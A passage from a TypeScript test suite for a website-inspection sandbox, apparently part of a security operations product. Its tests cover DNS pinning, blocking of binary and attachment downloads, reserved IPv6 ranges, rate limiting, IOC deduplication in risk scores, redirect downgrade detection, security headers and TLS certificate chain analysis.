    assert.equal(pdf.mimeType, 'application/pdf');
    assert.ok(pdf.filename.endsWith('.pdf'));
    assert.ok(Buffer.isBuffer(pdf.buffer));
    assert.ok(pdf.buffer.subarray(0, 8).toString('ascii').startsWith('%PDF-1.4'));

    const csv = await service.exportSandboxInvestigationReport('SBX-INV-1001', 'csv');
    assert.ok(csv.mimeType.includes('text/csv'));
    assert.ok(csv.filename.endsWith('.csv'));
    assert.ok(csv.buffer.toString('utf8').includes('SBX-INV-1001'));

    const auditLogs = await repo.auditLogs.findAll();
    const actions = new Set(
      auditLogs.filter((l) => l.resourceId === 'SBX-INV-1001').map((l) => l.action),
    );
    assert.equal(actions.has('sandbox.report.generated'), false);
    assert.ok(actions.has('sandbox.report.exported'));

    const reportHistory = await repo.reports.findAll();
    assert.ok(reportHistory.some((r) => r.filename === pdf.filename));
    assert.ok(reportHistory.some((r) => r.filename === csv.filename));
  });

  // =========================================================================
  // Stage 5C-1: Security Hardening & Correctness Fixes Verification Suite
  // =========================================================================

  // 24. Node.js 20+ custom DNS lookup callback compatibility ({ all: true } & single-address)
  await runTest('24. Stage 5C-1: Node.js 20+ pinned DNS lookup ({ all: true }) and live socket transport', async () => {
    const pinnedLookup = createPinnedDnsLookup('93.184.216.34', 4);

    // Case A: Node.js 20+ autoSelectFamily calls lookup(host, { all: true }, cb)
    const allResult = await new Promise<unknown>((resolve, reject) => {
      pinnedLookup('ignored-rebind-host.example', { all: true }, (err, address) => {
        if (err) reject(err);
        else resolve(address);
      });
    });
    assert.deepEqual(allResult, [{ address: '93.184.216.34', family: 4 }]);

    // Case B: Standard options without all: true
    const singleResult = await new Promise<{ address: unknown; family?: number }>(
      (resolve, reject) => {
        pinnedLookup('ignored.example', { family: 4 }, (err, address, family) => {
          if (err) reject(err);
          else resolve({ address, family });
        });
      },
    );
    assert.equal(singleResult.address, '93.184.216.34');
    assert.equal(singleResult.family, 4);

    // Case C: Legacy 2-argument lookup(host, cb)
    const legacyResult = await new Promise<{ address: unknown; family?: number }>(
      (resolve, reject) => {
        pinnedLookup('ignored.example', (err, address, family) => {
          if (err) reject(err);
          else resolve({ address, family });
        });
      },
    );
    assert.equal(legacyResult.address, '93.184.216.34');
    assert.equal(legacyResult.family, 4);

    // Case D: Real Node.js 20+ HTTP transport call using pinned IP + Host header
    let observedHostHeader = '';
    const server = http.createServer((req, res) => {
      observedHostHeader = req.headers.host ?? '';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<html><head><title>Pinned OK</title></head><body>Hello</body></html>');
    });
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    try {
      const port = (server.address() as AddressInfo).port;
      const response = await defaultSafeHttpTransport({
        url: new URL(`http://pinned-target.example:${port}/check`),
        pinnedIp: '127.0.0.1',
        pinnedFamily: 4,
        connectTimeoutMs: 2000,
        remainingTimeoutMs: 4000,
        maxResponseBytes: 64 * 1024,
        headers: { Connection: 'close' },
      });
      assert.equal(response.statusCode, 200);
      assert.equal(observedHostHeader, `pinned-target.example:${port}`);
      assert.ok(response.bodyText.includes('Pinned OK'));
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });

  // 25. Content-Disposition: attachment and missing Content-Type binary magic-byte rejection
  await runTest('25. Stage 5C-1: Reject Content-Disposition: attachment and binary magic bytes', async () => {
    assert.equal(isAttachmentContentDisposition('attachment; filename="payload.exe"'), true);
    assert.equal(isAttachmentContentDisposition('ATTACHMENT'), true);
    assert.equal(isAttachmentContentDisposition('inline; filename="page.html"'), false);

    assert.equal(detectBinaryMagicSignature(Buffer.from([0x4d, 0x5a, 0x90, 0x00])), 'PE/MZ executable');
    assert.equal(detectBinaryMagicSignature(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02])), 'ELF executable');
    assert.equal(detectBinaryMagicSignature(Buffer.from('%PDF-1.7\n')), 'PDF document');
    assert.equal(detectBinaryMagicSignature(Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14])), 'ZIP/OOXML archive');
    assert.equal(detectBinaryMagicSignature(Buffer.from('<html><body>Plain text</body></html>')), null);

    // Live transport verification against local ephemeral HTTP server
    const server = http.createServer((req, res) => {
      if (req.url === '/attachment') {
        res.writeHead(200, {
          'Content-Type': 'text/html',
          'Content-Disposition': 'attachment; filename="invoice.html"',
        });
        res.end('<html>not downloaded</html>');
        return;
      }
      if (req.url === '/missing-ct-pe') {
        res.statusCode = 200;
        res.end(Buffer.concat([Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]), Buffer.alloc(32, 0x41)]));
        return;
      }
      if (req.url === '/missing-ct-elf') {
        res.statusCode = 200;
        res.end(Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00]));
        return;
      }
      if (req.url === '/missing-ct-pdf') {
        res.statusCode = 200;
        res.end(Buffer.from('%PDF-1.5\n1 0 obj\n<<>>\nendobj\n'));
        return;
      }
      if (req.url === '/missing-ct-zip') {
        res.statusCode = 200;
        res.end(Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, 0x00, 0x00, 0x08]));
        return;
      }
      if (req.url === '/missing-ct-text') {
        res.statusCode = 200;
        res.end('<html><head><title>No Header Text</title></head><body>Safe HTML</body></html>');
        return;
      }
      if (req.url === '/oversized') {
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('A'.repeat(4096));
        return;
      }
      res.writeHead(404);
      res.end('Not Found');
    });

    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
    try {
      const port = (server.address() as AddressInfo).port;
      const callPath = (path: string, maxResponseBytes = 64 * 1024) =>
        defaultSafeHttpTransport({
          url: new URL(`http://binary-test.example:${port}${path}`),
          pinnedIp: '127.0.0.1',
          pinnedFamily: 4,
          connectTimeoutMs: 2000,
          remainingTimeoutMs: 4000,
          maxResponseBytes,
          headers: { Connection: 'close' },
        });

      for (const blockedPath of [
        '/attachment',
        '/missing-ct-pe',
        '/missing-ct-elf',
        '/missing-ct-pdf',
        '/missing-ct-zip',
      ]) {
        let code = '';
        try {
          await callPath(blockedPath);
        } catch (err) {
          code = err instanceof SafeHttpError ? err.code : '';
        }
        assert.equal(code, 'BINARY_BLOCKED', `Expected BINARY_BLOCKED for ${blockedPath}`);
      }

      // Plain UTF-8 HTML without Content-Type still allowed
      const textRes = await callPath('/missing-ct-text');
      assert.equal(textRes.statusCode, 200);
      assert.ok(textRes.bodyText.includes('Safe HTML'));

      // Response size limit remains enforced
      let sizeCode = '';
      try {
        await callPath('/oversized', 512);
      } catch (err) {
        sizeCode = err instanceof SafeHttpError ? err.code : '';
      }
      assert.equal(sizeCode, 'SIZE_LIMIT_EXCEEDED');
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }

    // Defense-in-depth inside safeFetchStaticWebsite with injected transport
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];
    const attachRes = await safeFetchStaticWebsite('https://files.example.com/download', {
      policy: LIVE_TEST_POLICY,
      dnsLookup: dnsOk,
      transport: async () => ({
        statusCode: 200,
        headers: {
          'content-type': 'text/plain',
          'content-disposition': 'attachment; filename="script.bat"',
        },
        bodyText: 'echo hi',
        bytesRead: 7,
        contentType: 'text/plain',
        binarySkipped: false,
      }),
    });
    assert.equal(attachRes.outcome, 'binary_blocked');
  });

  // 26. Additional IPv6 reserved ranges: Teredo, local-use NAT64, discard-only
  await runTest('26. Stage 5C-1: Block IPv6 Teredo (2001::/32), local-use NAT64 (64:ff9b:1::/48), and discard (100::/64)', () => {
    const blockedUrls = [
      'http://[2001::1]/',
      'https://[2001:0000:4136:e378:8000:63bf:3fff:fdd2]/',
      'http://[64:ff9b:1::1]/',
      'http://[64:ff9b:1:abcd::10.0.0.1]/',
      'http://[100::]/',
      'http://[100::1]/',
      'https://[100::ffff:ffff:ffff:ffff]/',
    ];
    for (const url of blockedUrls) {
      const res = validateAndNormalizeSandboxUrl(url);
      assert.equal(res.valid, false, `Expected reserved IPv6 URL ${url} to be blocked`);
      assert.equal(res.errorCode, 'BLOCKED_HOST_OR_IP');
    }

    assert.equal(classifyIpAddress('2001:0000:4136:e378::1').blockedForOutbound, true);
    assert.equal(classifyIpAddress('64:ff9b:1::1234').blockedForOutbound, true);
    assert.equal(classifyIpAddress('100::1').blockedForOutbound, true);

    // Public IPv6 outside reserved ranges must remain permitted
    assert.equal(classifyIpAddress('2001:4860:4860::8888').blockedForOutbound, false);
    assert.equal(validateAndNormalizeSandboxUrl('https://[2001:4860:4860::8888]/').valid, true);
  });

  // 27. Rate limiting & concurrency protection (HTTP 429) without affecting read-only routes
  await runTest('27. Stage 5C-1: Rate & concurrency protection returns HTTP 429 while preserving GET endpoints', async () => {
    const repo = new SimulatedSentinelRepository();
    const analysts = await repo.analysts.findAll();
    const lead = analysts.find((a) => a.role === 'soc_lead') ?? analysts[0];
    const sessionToken = generateSessionToken();
    const nowIso = new Date().toISOString();
    const expiresIso = new Date(Date.now() + 3_600_000).toISOString();
    await repo.auth.createCredential({
      analystId: lead.id,
      emailNormalized: lead.email.toLowerCase(),
      passwordHash: 'scrypt$v1$N=16384$r=8$p=1$dkLen=64$' + '0'.repeat(32) + '$' + '0'.repeat(128),
      isActive: true,
    });
    await repo.auth.createSession({
      tokenHash: hashSessionToken(sessionToken),
      analystId: lead.id,
      createdAt: nowIso,
      expiresAt: expiresIso,
      lastSeenAt: nowIso,
      userAgentSummary: 'SandboxFoundationTest/1.0',
    });
    const authCookie = `${SESSION_COOKIE_NAME}=${encodeURIComponent(sessionToken)}`;
    const service = new SentinelService(repo, new SecurityDetectionEngine());

    // Part A: Request-rate limiting (maxRequestsPerWindow = 2)
    const rateApp = express();
    rateApp.use(express.json());
    rateApp.use(
      '/api/sandbox',
      createSandboxRouter(service, {
        windowMs: 60_000,
        maxRequestsPerWindow: 2,
        maxConcurrent: 4,
      }),
    );
    const rateServer = http.createServer(rateApp);
    await new Promise<void>((resolve) => rateServer.listen(0, '127.0.0.1', resolve));

    try {
      const port = (rateServer.address() as AddressInfo).port;
      const urlBase = `http://127.0.0.1:${port}/api/sandbox`;

      const r1 = await fetch(`${urlBase}/investigations`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: JSON.stringify({
          url: 'https://rate-check-1.example.org/a',
          allowExternalProviders: false,
          allowAiAnalysis: false,
        }),
      });
      assert.equal(r1.status, 201);

      const r2 = await fetch(`${urlBase}/investigations/SBX-INV-1001/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: JSON.stringify({ allowExternalProviders: false, allowAiAnalysis: false }),
      });
      assert.equal(r2.status, 200);

      // 3rd mutation within window -> HTTP 429 with Retry-After
      const r3 = await fetch(`${urlBase}/investigations`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: JSON.stringify({ url: 'https://rate-check-3.example.org/c' }),
      });
      assert.equal(r3.status, 429);
      assert.ok(Number(r3.headers.get('retry-after')) >= 1);
      assert.equal(r3.headers.get('x-ratelimit-remaining'), '0');

      const r4 = await fetch(`${urlBase}/investigations/SBX-INV-1001/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: '{}',
      });
      assert.equal(r4.status, 429);

      // Read-only endpoints MUST remain completely unaffected (HTTP 200)
      const getList = await fetch(`${urlBase}/investigations`);
      assert.equal(getList.status, 200);
      const getDetail = await fetch(`${urlBase}/investigations/SBX-INV-1001`);
      assert.equal(getDetail.status, 200);
      const getReport = await fetch(`${urlBase}/investigations/SBX-INV-1001/report`);
      assert.equal(getReport.status, 200);
    } finally {
      await new Promise<void>((resolve) => rateServer.close(() => resolve()));
    }

    // Part B: Concurrency limiting (maxConcurrent = 1)
    let releaseFirst!: () => void;
    let firstEntered!: () => void;
    const firstEnteredPromise = new Promise<void>((resolve) => {
      firstEntered = resolve;
    });
    const firstGate = new Promise<void>((resolve) => {
      releaseFirst = resolve;
    });

    const originalAnalyze = service.analyzeSandboxInvestigation.bind(service);
    let slowOnce = true;
    service.analyzeSandboxInvestigation = async (id, options) => {
      if (slowOnce) {
        slowOnce = false;
        firstEntered();
        await firstGate;
      }
      return originalAnalyze(id, options);
    };

    const concApp = express();
    concApp.use(express.json());
    concApp.use(
      '/api/sandbox',
      createSandboxRouter(service, {
        windowMs: 60_000,
        maxRequestsPerWindow: 20,
        maxConcurrent: 1,
      }),
    );
    const concServer = http.createServer(concApp);
    await new Promise<void>((resolve) => concServer.listen(0, '127.0.0.1', resolve));

    try {
      const port = (concServer.address() as AddressInfo).port;
      const urlBase = `http://127.0.0.1:${port}/api/sandbox`;

      const inFlightPromise = fetch(`${urlBase}/investigations/SBX-INV-1001/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: JSON.stringify({ allowExternalProviders: false, allowAiAnalysis: false }),
      });

      await firstEnteredPromise;

      // Second concurrent mutation should receive HTTP 429
      const secondRes = await fetch(`${urlBase}/investigations/SBX-INV-1001/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: JSON.stringify({ allowExternalProviders: false, allowAiAnalysis: false }),
      });
      assert.equal(secondRes.status, 429);
      assert.ok(Number(secondRes.headers.get('retry-after')) >= 1);

      // Read-only route still returns 200 during max concurrency
      const readDuringLoad = await fetch(`${urlBase}/investigations`);
      assert.equal(readDuringLoad.status, 200);

      releaseFirst();
      const firstRes = await inFlightPromise;
      assert.equal(firstRes.status, 200);

      // Concurrency slot released cleanly after first completes
      const afterRelease = await fetch(`${urlBase}/investigations/SBX-INV-1001/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Cookie: authCookie },
        body: JSON.stringify({ allowExternalProviders: false, allowAiAnalysis: false }),
      });
      assert.equal(afterRelease.status, 200);
    } finally {
      await new Promise<void>((resolve) => concServer.close(() => resolve()));
    }
  });

  // 28. Duplicate internal IOC correlation deduplication (scoring & corroboration integrity)
  await runTest('28. Stage 5C-1: Single internal IOC is not double-scored or counted as independent corroboration', async () => {
    const now = new Date().toISOString();
    const domFinding: SandboxFinding = {
      id: 'FND-DOM-1',
      moduleId: 'domain_intelligence',
      title: 'Domain Matched Internal Indicator (MALICIOUS)',
      description: 'Matched IOC-TEST-900',
      severity: 'high',
      confidence: 90,
      evidence: [
        {
          id: 'EV-DOM-1',
          type: 'threat_intel_match',
          label: 'Internal Corpus Domain Match',
          value: 'IOC-TEST-900 (evil-phish.example)',
          detail: 'Matched feed',
          provenance: 'SIMULATED',
          reliability: 'medium',
          collectedAt: now,
        },
      ],
      source: 'Querytel Simulated Feed',
      provenance: 'SIMULATED',
      timestamp: now,
      analysisStatus: 'simulated',
      correlationKey: 'internal_ioc:IOC-TEST-900',
    };

    const tiFinding: SandboxFinding = {
      ...domFinding,
      id: 'FND-TI-1',
      moduleId: 'threat_intel_correlation',
      title: 'Correlated With Internal Threat Indicator IOC-TEST-900 (MALICIOUS)',
      evidence: [
        {
          ...domFinding.evidence[0],
          id: 'EV-TI-1',
          label: 'Sentinel IOC IOC-TEST-900',
        },
      ],
    };

    const singleAssessment = calculateSandboxRiskAssessment({
      modules: [],
      findings: [tiFinding],
      providerResults: [],
    });
    const duplicateAssessment = calculateSandboxRiskAssessment({
      modules: [],
      findings: [domFinding, tiFinding],
      providerResults: [],
    });

    assert.equal(duplicateAssessment.score, singleAssessment.score);
    assert.equal(duplicateAssessment.corroboratingSourcesCount, 1);
    assert.equal(duplicateAssessment.contributingFindings.length, 1);
    assert.equal(duplicateAssessment.contributingFindings[0].moduleId, 'threat_intel_correlation');
    assert.ok(duplicateAssessment.contributingFindings[0].rationale.includes('Deduplicated'));

    // Fallback deduplication without explicit correlationKey (legacy findings referencing same IOC ID)
    const legacyDom = { ...domFinding, correlationKey: undefined };
    const legacyTi = { ...tiFinding, correlationKey: undefined };
    const legacyDupAssessment = calculateSandboxRiskAssessment({
      modules: [],
      findings: [legacyDom, legacyTi],
      providerResults: [],
    });
    assert.equal(legacyDupAssessment.score, singleAssessment.score);
    assert.equal(legacyDupAssessment.corroboratingSourcesCount, 1);

    // Genuine independent corroboration (internal IOC + external VirusTotal) still grants bonus
    const externalVtFinding: SandboxFinding = {
      id: 'FND-VT-1',
      moduleId: 'threat_intel_correlation',
      title: 'VirusTotal Verdict: MALICIOUS',
      description: 'Independent external match',
      severity: 'high',
      confidence: 90,
      evidence: [
        {
          id: 'EV-VT-1',
          type: 'threat_intel_match',
          label: 'VirusTotal (url)',
          value: 'reputation=malicious',
          detail: 'External VT engines flagged URL',
          provenance: 'EXTERNAL_THREAT_INTEL',
          reliability: 'high',
          collectedAt: now,
        },
      ],
      source: 'VirusTotal',
      provenance: 'EXTERNAL_THREAT_INTEL',
      timestamp: now,
      analysisStatus: 'completed',
    };
    const corroboratedAssessment = calculateSandboxRiskAssessment({
      modules: [],
      findings: [domFinding, tiFinding, externalVtFinding],
      providerResults: [],
    });
    assert.equal(corroboratedAssessment.corroboratingSourcesCount, 2);
    assert.equal(corroboratedAssessment.contributingFindings.length, 2);
    assert.ok(corroboratedAssessment.score > singleAssessment.score);

    // End-to-end orchestrator check with a single internal domain IOC
    const customIoc: ThreatIndicator = {
      id: 'IOC-UNIT-DEDUP-1',
      type: 'domain',
      value: 'dedup-domain.example',
      reputation: 'malicious',
      reputationScore: 92,
      reputationRationale: 'Unit test malicious domain',
      confidence: 88,
      severity: 'high',
      description: 'Unit test malicious domain',
      threatActor: null,
      campaign: null,
      malwareFamily: null,
      sourceFeed: 'Unit Test Internal Feed',
      tags: ['phishing'],
      firstSeen: now,
      lastSeen: now,
      active: true,
      reviewed: false,
      sourceEvidence: [],
      comments: [],
      history: [],
      origin: 'SIMULATED',
      isSimulated: true,
    };
    const target = validateAndNormalizeSandboxUrl('https://dedup-domain.example/home').target!;
    const result = await executeSandboxInvestigation({
      investigation: {
        id: 'SBX-INV-DEDUP-TEST',
        target,
        status: 'queued',
        verdict: 'pending',
        createdAt: now,
        updatedAt: now,
        completedAt: null,
        createdByAnalystId: 'ANL-1',
        createdByAnalystName: 'Test Analyst',
        origin: 'LOCAL_TELEMETRY',
        isSimulated: false,
        inspectionMode: 'static_only',
        modules: [],
        findings: [],
        evidence: [],
        providerResults: [],
        riskAssessment: null,
        aiAnalysis: null,
        report: null,
        linkedIncidentId: null,
        linkedEventIds: [],
        linkedIndicatorIds: [],
        notes: [],
      },
      internalIndicators: [customIoc],
      internalEvents: [],
      internalDetections: [],
      internalIncidents: [],
      providerRegistry: new ExternalThreatIntelRegistry(),
      allowExternalProviders: false,
      allowAiAnalysis: false,
    });
    assert.ok(result.riskAssessment);
    assert.equal(result.riskAssessment.contributingFindings.length, 1);
    assert.equal(result.riskAssessment.corroboratingSourcesCount, 1);
  });

  // 29. Per-hop redirect_hop evidence records & HTTPS-to-HTTP downgrade detection
  await runTest('29. Stage 5C-1: Individual redirect_hop evidence per redirect and HTTPS-to-HTTP downgrade detection', async () => {
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];

    // Case A: Multi-hop HTTPS -> HTTPS -> HTTPS (2 redirects, NO downgrade)
    const httpsChainTransport: SafeHttpTransportFn = async (params) => {
      if (params.url.href === 'https://hop1.example.org/start') {
        const headers: Record<string, string> = { location: 'https://hop2.example.org/middle' };
        return {
          statusCode: 302,
          headers,
          bodyText: '',
          bytesRead: 0,
          contentType: 'text/plain',
          binarySkipped: false,
        };
      }
      if (params.url.href === 'https://hop2.example.org/middle') {
        const headers: Record<string, string> = { location: 'https://hop3.example.org/final' };
        return {
          statusCode: 301,
          headers,
          bodyText: '',
          bytesRead: 0,
          contentType: 'text/plain',
          binarySkipped: false,
        };
      }
      const headers: Record<string, string> = {
        'content-type': 'text/html',
        'strict-transport-security': 'max-age=31536000; includeSubDomains',
        'content-security-policy': "default-src 'self'",
        'x-frame-options': 'DENY',
        'x-content-type-options': 'nosniff',
      };
      return {
        statusCode: 200,
        headers,
        bodyText: '<html><head><title>Final Page</title></head><body>OK</body></html>',
        bytesRead: 64,
        contentType: 'text/html',
        binarySkipped: false,
      };
    };

    const httpsTarget = validateAndNormalizeSandboxUrl('https://hop1.example.org/start').target!;
    const httpsOut = await runWebsiteInspectionModule({
      target: httpsTarget,
      policy: LIVE_TEST_POLICY,
      dnsLookup: dnsOk,
      transport: httpsChainTransport,
    });

    const redirectFinding = httpsOut.module.findings.find((f) =>
      f.title.includes('Multi-Hop HTTP Redirect Chain'),
    );
    assert.ok(redirectFinding, 'Expected redirect chain finding');
    const hopEvidence = redirectFinding.evidence.filter((e) => e.type === 'redirect_hop');
    assert.equal(hopEvidence.length, 2, 'Expected 1 individual redirect_hop evidence per redirect');
    assert.ok(hopEvidence[0].value.includes('https://hop1.example.org/start -> https://hop2.example.org/middle'));
    assert.ok(hopEvidence[1].value.includes('https://hop2.example.org/middle -> https://hop3.example.org/final'));
    assert.equal(httpsOut.module.metadata?.redirectHops, 2);
    assert.equal(httpsOut.module.metadata?.httpsDowngradeDetected, false);
    assert.equal(
      httpsOut.module.findings.some((f) => f.title.includes('Protocol Downgrade')),
      false,
    );

    // Case B: HTTPS -> HTTP protocol downgrade redirect
    const downgradeTransport: SafeHttpTransportFn = async (params) => {
      if (params.url.href === 'https://secure-login.example.org/auth') {
        const headers: Record<string, string> = {
          location: 'http://plaintext-login.example.org/auth',
        };
        return {
          statusCode: 302,
          headers,
          bodyText: '',
          bytesRead: 0,
          contentType: 'text/plain',
          binarySkipped: false,
        };
      }
      const headers: Record<string, string> = { 'content-type': 'text/html' };
      return {
        statusCode: 200,
        headers,
        bodyText: '<html><body>Plaintext landing</body></html>',
        bytesRead: 43,
        contentType: 'text/html',
        binarySkipped: false,
      };
    };

    const downgradeTarget = validateAndNormalizeSandboxUrl(
      'https://secure-login.example.org/auth',
    ).target!;
    const downgradeOut = await runWebsiteInspectionModule({
      target: downgradeTarget,
      policy: LIVE_TEST_POLICY,
      dnsLookup: dnsOk,
      transport: downgradeTransport,
    });

    const downgradeFinding = downgradeOut.module.findings.find((f) =>
      f.title.includes('HTTPS-to-HTTP Protocol Downgrade Redirect Detected'),
    );
    assert.ok(downgradeFinding, 'Expected HTTPS-to-HTTP downgrade finding');
    assert.equal(downgradeFinding.severity, 'high');
    assert.equal(downgradeOut.module.metadata?.httpsDowngradeDetected, true);
    assert.equal(downgradeOut.module.metadata?.httpsDowngradeCount, 1);
    const downgradeHopEv = downgradeOut.module.findings
      .flatMap((f) => f.evidence)
      .filter((e) => e.type === 'redirect_hop');
    assert.equal(downgradeHopEv.length, 1);
    assert.ok(downgradeHopEv[0].label.includes('HTTPS->HTTP Downgrade'));
  });

  // 30. HTTP security header evaluation (HSTS, CSP, X-Frame-Options, X-Content-Type-Options)
  await runTest('30. Stage 5C-1: HTTP security headers evaluation (present, missing, weak, HTTP N/A)', async () => {
    // Hardened HTTPS headers
    const strongEval = evaluateHttpSecurityHeaders(
      {
        'strict-transport-security': 'max-age=31536000; includeSubDomains; preload',
        'content-security-policy': "default-src 'self'; object-src 'none'",
        'x-frame-options': 'DENY',
        'x-content-type-options': 'nosniff',
      },
      'https://hardened.example.org/',
    );
    assert.equal(strongEval.presentHeaders.length, 4);
    assert.equal(strongEval.missingHeaders.length, 0);
    assert.equal(strongEval.weakHeaders.length, 0);

    // Weak headers + CSP frame-ancestors satisfying X-Frame-Options
    const weakEval = evaluateHttpSecurityHeaders(
      {
        'strict-transport-security': 'max-age=0',
        'content-security-policy': "default-src 'self' 'unsafe-inline'; frame-ancestors 'none'",
        'x-content-type-options': 'invalid-token',
      },
      'https://weak.example.org/',
    );
    assert.ok(weakEval.weakHeaders.includes('Strict-Transport-Security'));
    assert.ok(weakEval.weakHeaders.includes('Content-Security-Policy'));
    assert.ok(weakEval.weakHeaders.includes('X-Content-Type-Options'));
    assert.equal(
      weakEval.checks.find((c) => c.headerName === 'X-Frame-Options')?.status,
      'satisfied_by_csp',
    );

    // Plaintext HTTP -> HSTS marked not_applicable_http, not missing
    const httpEval = evaluateHttpSecurityHeaders({}, 'http://plain.example.org/');
    assert.equal(
      httpEval.checks.find((c) => c.headerName === 'Strict-Transport-Security')?.status,
      'not_applicable_http',
    );
    assert.equal(httpEval.missingHeaders.includes('Strict-Transport-Security'), false);
    assert.deepEqual(httpEval.missingHeaders.sort(), [
      'Content-Security-Policy',
      'X-Content-Type-Options',
      'X-Frame-Options',
    ]);

    // End-to-end Website Inspection reporting missing headers on HTTPS
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];
    const target = validateAndNormalizeSandboxUrl('https://unhardened.example.org/').target!;
    const out = await runWebsiteInspectionModule({
      target,
      policy: LIVE_TEST_POLICY,
      dnsLookup: dnsOk,
      transport: async () => ({
        statusCode: 200,
        headers: { 'content-type': 'text/html' },
        bodyText: '<html><head><title>Plain Site</title></head><body>Hello</body></html>',
        bytesRead: 66,
        contentType: 'text/html',
        binarySkipped: false,
      }),
    });

    const headerFinding = out.module.findings.find(
      (f) => f.source === 'Querytel Sentinel HTTP Header Inspector',
    );
    assert.ok(headerFinding, 'Expected HTTP Header Inspector finding');
    assert.equal(headerFinding.severity, 'low');
    assert.equal(
      headerFinding.evidence.filter((e) => e.type === 'http_header').length,
      4,
      'Expected all 4 security headers reported as individual http_header evidence items',
    );
    assert.deepEqual(
      [...((out.module.metadata?.securityHeadersMissing as string[]) ?? [])].sort(),
      [
        'Content-Security-Policy',
        'Strict-Transport-Security',
        'X-Content-Type-Options',
        'X-Frame-Options',
      ],
    );
  });

  // =========================================================================
  // Stage 5C-2: Advanced SSL/TLS Certificate Analysis Verification Suite
  // =========================================================================

  const FIXED_NOW_MS = Date.parse('2026-06-15T12:00:00.000Z');
  const makeMockTlsSummary = (
    overrides: Partial<TlsHandshakeSummary> = {},
  ): TlsHandshakeSummary => {
    const validFrom = overrides.validFrom ?? '2026-03-01T00:00:00.000Z';
    const validTo = overrides.validTo ?? '2026-12-01T00:00:00.000Z';
    const subjectCN = overrides.subjectCN ?? 'portal.example.org';
    const issuerCN = overrides.issuerCN ?? 'Example Intermediate CA';
    const fp256 =
      overrides.fingerprint256 ??
      'AA:BB:CC:DD:EE:FF:00:11:22:33:44:55:66:77:88:99:AA:BB:CC:DD:EE:FF:00:11:22:33:44:55:66:77:88:99';
    return {
      authorized: true,
      authorizationError: null,
      protocol: 'TLSv1.3',
      cipherName: 'TLS_AES_256_GCM_SHA384',
      cipherStandardName: 'TLS_AES_256_GCM_SHA384',
      cipherVersion: 'TLSv1.3',
      subjectCN,
      issuerCN,
      validFrom,
      validTo,
      subjectAltNames: ['DNS:portal.example.org', 'DNS:*.portal.example.org'],
      fingerprint256: fp256,
      keyType: 'RSA',
      keySizeBits: 2048,
      ecCurve: null,
      selfSigned: false,
      chain: [
        {
          depth: 0,
          subjectCN,
          subjectO: 'Example Org',
          issuerCN,
          issuerO: 'Example Trust Services',
          validFrom,
          validTo,
          fingerprint256: fp256,
          serialNumber: '01AB23CD',
          keyType: 'RSA',
          keySizeBits: 2048,
          ecCurve: null,
          isSelfSigned: false,
          isCa: false,
        },
        {
          depth: 1,
          subjectCN: issuerCN,
          subjectO: 'Example Trust Services',
          issuerCN: 'Example Root CA',
          issuerO: 'Example Trust Services',
          validFrom: '2022-01-01T00:00:00.000Z',
          validTo: '2030-01-01T00:00:00.000Z',
          fingerprint256:
            '11:22:33:44:55:66:77:88:99:00:11:22:33:44:55:66:77:88:99:00:11:22:33:44:55:66:77:88:99:00:11:22',
          serialNumber: '02FF',
          keyType: 'RSA',
          keySizeBits: 4096,
          ecCurve: null,
          isSelfSigned: false,
          isCa: true,
        },
        {
          depth: 2,
          subjectCN: 'Example Root CA',
          subjectO: 'Example Trust Services',
          issuerCN: 'Example Root CA',
          issuerO: 'Example Trust Services',
          validFrom: '2020-01-01T00:00:00.000Z',
          validTo: '2035-01-01T00:00:00.000Z',
          fingerprint256:
            'FF:EE:DD:CC:BB:AA:99:88:77:66:55:44:33:22:11:00:FF:EE:DD:CC:BB:AA:99:88:77:66:55:44:33:22:11:00',
          serialNumber: '0001',
          keyType: 'RSA',
          keySizeBits: 4096,
          ecCurve: null,
          isSelfSigned: true,
          isCa: true,
        },
      ],
      cycleDetected: false,
      depthLimitExceeded: false,
      ...overrides,
    };
  };

  // 31. Valid complete certificate chain + SHA-256 fingerprint extraction
  await runTest('31. Stage 5C-2: Valid complete certificate chain & SHA-256 fingerprint extraction', async () => {
    const target = validateAndNormalizeSandboxUrl('https://portal.example.org/login').target!;
    const summary = makeMockTlsSummary();
    const mod = await runSslTlsAnalysisModule({
      target,
      pinnedIp: '93.184.216.34',
      policy: LIVE_TEST_POLICY,
      tlsProbe: async () => summary,
      nowMs: FIXED_NOW_MS,
    });

    assert.equal(mod.status, 'completed');
    assert.equal(mod.metadata?.authorized, true);
    assert.equal(mod.metadata?.chainDepth, 3);
    assert.equal(mod.metadata?.fingerprint256, summary.fingerprint256);
    assert.equal((mod.metadata?.chainFingerprints as string[])?.length, 3);
    assert.equal(mod.metadata?.hostnameMatched, true);
    assert.equal(mod.metadata?.isExpired, false);
    assert.equal(mod.metadata?.isNotYetValid, false);
    assert.equal(mod.metadata?.isExpiringSoon, false);
    assert.equal(mod.metadata?.isNewlyIssued, false);
    assert.equal(mod.metadata?.cipherStrength, 'strong');
    assert.equal(mod.metadata?.keyType, 'RSA');
    assert.equal(mod.metadata?.keySizeBits, 2048);

    // Only informational verified finding, contributing 0 risk points
    assert.equal(mod.findings.length, 1);
    assert.equal(mod.findings[0].severity, 'info');
